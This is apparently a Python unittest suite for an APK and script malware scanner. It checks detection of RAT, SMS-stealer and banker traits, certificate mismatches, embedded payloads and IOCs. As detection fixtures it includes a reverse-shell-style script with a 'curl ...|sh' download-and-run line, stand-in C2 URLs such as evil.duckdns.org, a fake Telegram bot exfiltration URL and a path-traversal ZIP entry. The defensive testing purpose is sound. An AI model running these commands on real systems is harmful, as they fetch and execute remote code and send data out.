import os, sys, tempfile, unittest, json, zipfile, io
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
TMP = tempfile.mkdtemp()
os.environ["SHADOWSTATIC_HOME"] = os.path.join(TMP, "home")

from tests.axml_builder import manifest, make_apk
from tests.fixtures_certs import DEBUG_DER, GOOD_DER, DEBUG_SHA256, GOOD_SHA256
from analysis.apk_parser import parse_manifest
from analysis.apk_cert import extract_signing
from analysis.ioc import extract_iocs
from core.pipeline import scan_file
from core import history, trusted
from output.exporter import build_report, export_html, export_json

def p(n): return os.path.join(TMP, n)

SCRIPT = "import socket,pty\ns=socket.socket()\npty.spawn('/bin/sh')\nimport os\nos.system('curl http://8.8.8.8/x|sh')\n"
def write(path, text):
    with open(path, "w") as f: f.write(text)

ACC = "android.permission.BIND_ACCESSIBILITY_SERVICE"
BOOT = "android.intent.action.BOOT_COMPLETED"
SMS = "android.provider.Telephony.SMS_RECEIVED"


class ParserTests(unittest.TestCase):
    def test_parser_utf16_utf8_and_resid(self):
        for kw in ({}, {"utf8": True}, {"blank_attr_names": True}):
            m = parse_manifest(manifest("com.x.app", ["SEND_SMS"], ["com.x.Svc"], debuggable=True, **kw))
            self.assertEqual(m["min_sdk"], 21); self.assertEqual(m["target_sdk"], 33)
            self.assertIn("android.permission.SEND_SMS", m["permissions"])
            self.assertEqual(m["services"], ["com.x.Svc"]); self.assertTrue(m["debuggable"])
            self.assertEqual(m["version_name"], "1.2.3")

    def test_component_attrs_actions_launcher(self):
        comps = [{"type": "service", "name": "com.x.Acc", "permission": ACC, "exported": True},
                 {"type": "receiver", "name": "com.x.Boot", "actions": [BOOT]},
                 {"type": "receiver", "name": "com.x.Sms", "actions": [SMS], "priority": 999}]
        for kw in ({}, {"blank_attr_names": True}, {"utf8": True}):
            m = parse_manifest(manifest("com.x.app", components=comps, label="System Service", **kw))
            by = {c["name"]: c for c in m["components"]}
            self.assertEqual(by["com.x.Acc"]["permission"], ACC); self.assertTrue(by["com.x.Acc"]["exported"])
            self.assertEqual(by["com.x.Boot"]["actions"], [BOOT])
            self.assertEqual(by["com.x.Sms"]["priority"], 999)
            self.assertTrue(m["has_launcher"]); self.assertEqual(m["app_label"], "System Service")
        self.assertFalse(parse_manifest(manifest("com.x.app", launcher=False))["has_launcher"])


class CertTests(unittest.TestCase):
    def _extract(self, name, **kw):
        make_apk(p(name), manifest("com.c.app"), ["x"], **kw)
        with open(p(name), "rb") as fh:
            raw = fh.read()
        with zipfile.ZipFile(p(name)) as z:
            return extract_signing(raw, z)

    def test_v1_and_v2_extraction(self):
        r = self._extract("both.apk", v1_certs=[DEBUG_DER], v2_certs=[GOOD_DER])
        self.assertEqual(r["schemes"], ["v1", "v2"])
        fps = {c["sha256"] for c in r["certificates"]}
        self.assertEqual(fps, {DEBUG_SHA256, GOOD_SHA256})
        good = next(c for c in r["certificates"] if c["sha256"] == GOOD_SHA256)
        self.assertIn("CN=Good Dev Release", good["subject"]); self.assertTrue(good["self_signed"])
        self.assertEqual(good["sig_algo"], "sha256WithRSA"); self.assertTrue(good["not_after"].startswith("2051"))

    def test_v3_and_dedupe(self):
        r = self._extract("v3.apk", v1_certs=[GOOD_DER], v2_certs=[GOOD_DER], block_id=0xF05368C0)
        self.assertEqual(r["schemes"], ["v1", "v3"]); self.assertEqual(len(r["certificates"]), 1)

    def test_unsigned_and_garbage(self):
        self.assertEqual(self._extract("uns.apk")["certificates"], [])
        make_apk(p("g.apk"), manifest("com.c.app"), ["x"], extra={"META-INF/X.RSA": b"garbage"})
        with open(p("g.apk"), "rb") as fh, zipfile.ZipFile(p("g.apk")) as z:
            r = extract_signing(fh.read(), z)
        self.assertTrue(r["errors"])    # no crash, error reported

    def test_debug_signed_flagged_and_unsigned_flagged(self):
        make_apk(p("dbg.apk"), manifest("com.d.app"), ["x"], v2_certs=[DEBUG_DER])
        r = scan_file(p("dbg.apk"))
        self.assertIn("debug-signed", r["apk"]["tags"])
        self.assertTrue(any(e["engine"] == "Certificate Analyzer" and e["detected"] for e in r["engines"]))
        make_apk(p("uns2.apk"), manifest("com.d.app"), ["x"])
        self.assertIn("unsigned", scan_file(p("uns2.apk"))["apk"]["tags"])

    def test_trusted_store_match_and_mismatch(self):
        make_apk(p("orig.apk"), manifest("com.bank.real"), ["x"], v2_certs=[GOOD_DER])
        make_apk(p("mod.apk"), manifest("com.bank.real"), ["x"], v2_certs=[DEBUG_DER])
        self.assertEqual(scan_file(p("orig.apk"))["apk"]["signing"]["trust"], "unknown")
        trusted.add("com.bank.real", [GOOD_SHA256])
        self.assertEqual(scan_file(p("orig.apk"))["apk"]["signing"]["trust"], "match")
        r = scan_file(p("mod.apk"))
        self.assertEqual(r["apk"]["signing"]["trust"], "mismatch")
        self.assertIn("signature-mismatch", r["apk"]["tags"])
        self.assertIn(r["risk"], ("HIGH", "CRITICAL", "MEDIUM"))
        self.assertGreaterEqual(r["apk"]["score_breakdown"]["cert"], 40)
        self.assertNotIn("signature-mismatch", scan_file(p("orig.apk"))["apk"]["tags"])


class ApkScanTests(unittest.TestCase):
    def test_clean_apk_not_flagged(self):
        make_apk(p("clean.apk"), manifest("com.good.app", ["ACCESS_FINE_LOCATION", "INTERNET"]),
                 ["Ljava/lang/reflect/Method;->invoke", "Ljava/lang/System;->loadLibrary",
                  "Landroid/location/LocationManager;", "https://schemas.android.com/apk/res/android",
                  "https://api.good.app/v1"], elf=True, v2_certs=[GOOD_DER])
        r = scan_file(p("clean.apk"))
        self.assertEqual(r["risk"], "LOW")
        self.assertIn("contains-elf", r["apk"]["tags"]); self.assertIn("reflection", r["apk"]["tags"])
        self.assertEqual(r["iocs"]["URL"], ["https://api.good.app/v1"])
        self.assertEqual(r["apk"]["score_breakdown"]["cert"], 0)

    def test_accessibility_declared_in_component_is_detected(self):
        # real RATs declare the permission on <service android:permission>, not <uses-permission>
        comps = [{"type": "service", "name": "com.rat.Acc", "permission": ACC, "exported": True},
                 {"type": "receiver", "name": "com.rat.Boot", "actions": [BOOT]}]
        make_apk(p("rat.apk"), manifest("com.rat.app", ["SYSTEM_ALERT_WINDOW", "INTERNET"], components=comps,
                                        launcher=False, label="System Service"),
                 ["x"], v2_certs=[DEBUG_DER])
        r = scan_file(p("rat.apk")); a = r["apk"]
        self.assertIn("BIND_ACCESSIBILITY_SERVICE", a["permissions"])
        self.assertTrue(any("Overlay + Accessibility" in c["name"] for c in a["combos"]))
        for t in ("starts-on-boot", "no-launcher-icon", "generic-app-label", "debug-signed"):
            self.assertIn(t, a["tags"], t)
        self.assertIn(r["risk"], ("HIGH", "CRITICAL"))
        self.assertTrue(a["reasons"] and a["reasons"][0]["points"] >= a["reasons"][-1]["points"])
        self.assertEqual(r["breakdown"]["normalized"], min(100, round(r["breakdown"]["total"])))

    def test_sms_stealer_manifest_signals(self):
        comps = [{"type": "receiver", "name": "com.s.Sms", "actions": [SMS], "priority": 999}]
        make_apk(p("sms.apk"), manifest("com.s.app", ["READ_SMS", "RECEIVE_SMS", "INTERNET"], components=comps),
                 ["x"], v2_certs=[GOOD_DER])
        a = scan_file(p("sms.apk"))["apk"]
        self.assertIn("listens-sms", a["tags"])
        self.assertTrue(any("OTP" in c["name"] for c in a["combos"]))

    def test_pua_lucky_patcher_like(self):
        dex = (["com.android.vending.billing.InAppBillingService.LUCK", "/system/xbin/su",
                "Ldalvik/system/DexClassLoader;", "Landroid/os/Debug;->isDebuggerConnected",
                "Landroid/telephony/TelephonyManager;"]
               + [f"La/{chr(97+i%26)}/{chr(97+(i//26)%26)}{chr(97+(i//7)%26)};" for i in range(300)])
        make_apk(p("lp.apk"), manifest("com.dimonvideo.luckypatcher", ["READ_PHONE_STATE", "REQUEST_INSTALL_PACKAGES"]),
                 dex, elf=True, v2_certs=[GOOD_DER])
        r = scan_file(p("lp.apk"))
        self.assertTrue(r["status"].startswith("RISKWARE / PUA"), r["status"])
        self.assertEqual(r["risk"], "MEDIUM")
        for t in ("sudo", "obfuscated", "contains-elf", "telephony", "detect-debug-environment", "runtime-modules"):
            self.assertIn(t, r["apk"]["tags"], t)
        self.assertTrue(any(e["engine"] == "PUA / Riskware" and e["detected"] for e in r["engines"]))

    def test_banker_pattern(self):
        make_apk(p("bank.apk"), manifest("com.fake.bank", ["SYSTEM_ALERT_WINDOW", "BIND_ACCESSIBILITY_SERVICE",
                 "READ_SMS", "SEND_SMS", "RECEIVE_SMS", "REQUEST_INSTALL_PACKAGES"]),
                 ["Ldalvik/system/DexClassLoader;", "Ljava/lang/Runtime;->exec", "Landroid/telephony/SmsManager;"])
        r = scan_file(p("bank.apk"))
        self.assertIn(r["risk"], ("HIGH", "CRITICAL")); self.assertGreaterEqual(len(r["apk"]["combos"]), 2)

    def test_corrupt_manifest_fallback_and_bad_zip(self):
        make_apk(p("bad.apk"), b"garbage SEND_SMS garbage", ["x"])
        r = scan_file(p("bad.apk")); self.assertIn("SEND_SMS", r["apk"]["permissions"]); self.assertTrue(r["apk"]["notes"])
        with open(p("fake.apk"), "wb") as f: f.write(b"not a zip")
        r = scan_file(p("fake.apk")); self.assertEqual(r["kind"], "script")


class ContentsAndIocTests(unittest.TestCase):
    def test_embedded_apk_disguised_and_entropy(self):
        inner = io.BytesIO()
        with zipfile.ZipFile(inner, "w") as z:
            z.writestr("AndroidManifest.xml", manifest("com.inner")); z.writestr("classes.dex", b"dex\n035\0x")
        rnd = os.urandom(20000)
        make_apk(p("drop.apk"), manifest("com.drop.app"), ["x"], v2_certs=[GOOD_DER], extra={
            "assets/update.dat": inner.getvalue(),
            "assets/logo.png": b"\x7fELF" + b"\0" * 100,
            "assets/blob.bin": rnd,
            "assets/real.png": b"\x89PNG" + os.urandom(20000)})
        r = scan_file(p("drop.apk")); ct = r["apk"]["contents"]
        kinds = {(f["kind"], f["detail"].split(" ")[0]) for f in ct["findings"]}
        self.assertIn(("embedded-apk", "assets/update.dat"), kinds)
        self.assertIn(("disguised", "assets/logo.png"), kinds)
        self.assertIn(("high-entropy", "assets/blob.bin"), kinds)
        self.assertNotIn(("embedded-elf", "assets/logo.png"), kinds)       # not double-counted
        self.assertFalse(any(d == "assets/real.png" for _, d in kinds))   # genuine PNG not flagged
        self.assertTrue(any(e["engine"] == "Embedded Payload" and e["detected"] for e in r["engines"]))

    def test_ioc_engine_sees_apk_ioc_hits(self):
        make_apk(p("ioc2.apk"), manifest("com.ioc2.app"), ["http://evil.duckdns.org/x"], v2_certs=[GOOD_DER])
        r = scan_file(p("ioc2.apk"))
        self.assertTrue(any(e["engine"] == "IOC Analyzer" and e["detected"] for e in r["engines"]))

    def test_zip_anomalies(self):
        import warnings
        make_apk(p("zz.apk"), manifest("com.zz.app"), ["x"])
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            with zipfile.ZipFile(p("zz.apk"), "a") as z:
                z.writestr("../evil.txt", b"hello"); z.writestr("classes.dex", b"dup")
        ct = scan_file(p("zz.apk"))["apk"]["contents"]
        names = {f["name"] for f in ct["findings"]}
        self.assertIn("Path traversal entry name", names); self.assertIn("Duplicate ZIP entries", names)

    def test_apk_ioc_patterns(self):
        tok = "123456789:" + "A" * 35
        make_apk(p("ioc.apk"), manifest("com.ioc.app"),
                 [f"https://api.telegram.org/bot{tok}/sendMessage", "http://evil.duckdns.org/gate",
                  "http://45.12.9.7:8080/x"], v2_certs=[GOOD_DER])
        names = {h["name"] for h in scan_file(p("ioc.apk"))["apk"]["ioc_hits"]}
        self.assertTrue({"Telegram bot token", "Dynamic DNS / tunnel", "URL with raw IP"} <= names)

    def test_public_dns_is_info_not_threat(self):
        iocs = extract_iocs("curl http://1.1.1.1/keys; ping 8.8.8.8; connect 6.6.6.6")
        self.assertIn("Public DNS (info)", iocs); self.assertEqual(iocs["IPv4"], ["6.6.6.6"])


class ReportTests(unittest.TestCase):
    def test_script_path_and_reports(self):
        write(p("s.py"), SCRIPT)
        r = scan_file(p("s.py")); self.assertEqual(r["kind"], "script")
        rep = build_report(r)
        export_json(rep, p("r.json")); export_html(rep, p("r.html"))
        with open(p("r.html")) as f: self.assertIn("ShadowStatic Report", f.read())
        with open(p("r.json")) as f: self.assertNotIn("virustotal", json.load(f))

    def test_apk_report_json_and_html(self):
        make_apk(p("rep.apk"), manifest("com.rep.app", ["READ_SMS"]), ["x"], v2_certs=[DEBUG_DER])
        rep = build_report(scan_file(p("rep.apk")))
        export_json(rep, p("a.json")); export_html(rep, p("a.html"))
        with open(p("a.json")) as f:
            j = json.load(f)
        self.assertEqual(j["apk"]["signing"]["certificates"][0]["sha256"], DEBUG_SHA256)
        with open(p("a.html")) as f:
            h = f.read()
        for s in ("Signing certificate", "Score reasons", "APK contents"): self.assertIn(s, h)

    def test_history_cache(self):
        write(p("s2.py"), SCRIPT + "# unique\n")
        r = scan_file(p("s2.py")); rep = build_report(r)
        self.assertIsNone(history.find_cached(rep["file_info"]["hashes"]["sha256"]))
        history.record(rep)
        self.assertIsNotNone(history.find_cached(rep["file_info"]["hashes"]["sha256"]))
        self.assertEqual(len(history.recent(5)), 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
